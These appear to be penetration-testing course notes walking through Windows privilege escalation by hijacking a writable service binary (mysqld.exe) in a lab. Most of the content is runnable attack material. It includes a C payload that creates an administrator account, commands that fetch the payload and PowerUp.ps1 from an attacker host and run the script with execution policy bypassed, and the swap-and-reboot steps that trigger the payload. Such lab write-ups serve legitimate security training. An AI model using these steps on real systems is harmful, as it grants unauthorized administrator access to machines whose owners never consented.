
---

## 🔓 17.2.1 – Service Binary Hijacking

### 🧼 Scenario
A service binary has **insecure file permissions** — users can **replace it with a malicious executable**.

---
### **Use RDP
***When using a network logon such as WinRM or a bind shell, Get-CimInstance and Get-Service will result in a "permission denied" error when querying for services with a non-administrative user. Using an interactive logon such as RDP solves this problem.
## 🧾 Enumeration

### 🔍 Find Running Services
```powershell
Get-CimInstance -ClassName win32_service | Select Name, State, PathName | Where-Object {$_.State -like 'Running'}
```

#### Example Result:
```
Name        : mysql
PathName    : C:\xampp\mysql\bin\mysqld.exe ...
```

### 🛡️ Check Binary Permissions
```powershell
icacls "C:\xampp\mysql\bin\mysqld.exe"
```

#### Output:
```
BUILTIN\Users:(F) ✅ ← Full Control!
```

---

## 💣 Create Malicious Binary

### 🔧 Code: `adduser.c`
```c
#include <stdlib.h>
int main () {
  system ("net user dave2 password123! /add");
  system ("net localgroup administrators dave2 /add");
  return 0;
}
```

### 🧪 Cross-compile on Kali
```bash
x86_64-w64-mingw32-gcc adduser.c -o adduser.exe
```

---

## 🚚 Deploy Payload

### 📤 Transfer to target
```powershell
iwr -uri http://<KALI-IP>/adduser.exe -Outfile adduser.exe
```

### 🔁 Replace mysqld.exe
```powershell
move C:\xampp\mysql\bin\mysqld.exe mysqld.bak
move .\adduser.exe C:\xampp\mysql\bin\mysqld.exe
```

---

## 🔄 Trigger Execution

### ❌ Can't manually restart:
```powershell
net stop mysql → Access Denied
```

### ✅ Service is Auto-Start?
```powershell
Get-CimInstance -ClassName win32_service | Select Name, StartMode | Where-Object {$_.Name -like 'mysql'}
# Output: StartMode: Auto
```

### ✅ Has Reboot Rights?
```powershell
whoami /priv
# SeShutdownPrivilege → Present ✅
```

### 🔁 Reboot
```powershell
shutdown /r /t 0
```

---

## ✅ Post-Reboot Check

### 👀 Confirm PrivEsc Worked
```powershell
Get-LocalGroupMember administrators
```

#### Output:
```
CLIENTWK220\dave2 ✅ ← Added!
```

---

## 🔁 Cleanup

```powershell
Remove-Item C:\xampp\mysql\bin\mysqld.exe
move mysqld.bak C:\xampp\mysql\bin\mysqld.exe
shutdown /r /t 0
```

---

## 🧰 Bonus: PowerUp.ps1

### 📥 Download & Run
```powershell
iwr -uri http://<KALI-IP>/PowerUp.ps1 -Outfile PowerUp.ps1
powershell -ep bypass
. .\PowerUp.ps1
```

### 🔎 Check for Writable Services
```powershell
Get-ModifiableServiceFile
```

### ❗ Issue:
```powershell
Install-ServiceBinary -Name 'mysql' 
# → Error due to argument path parsing bug
```

➡️ **Manually exploit instead.**

---

## 📌 Key Takeaways

- 🔧 Always check **binary permissions** of services.
- 📉 Users with `(F)` on a binary can **hijack execution**.
- 🔄 Reboot can **trigger execution** if service = AutoStart.
- 🛠️ Tools like PowerUp help, but can miss vectors (e.g., argument parsing bugs).
- 🧠 Don't blindly trust automated tools — **manual validation matters**.

---

✅ **Success**: Used a writable service binary to escalate from `dave` → `dave2 (Admin)`
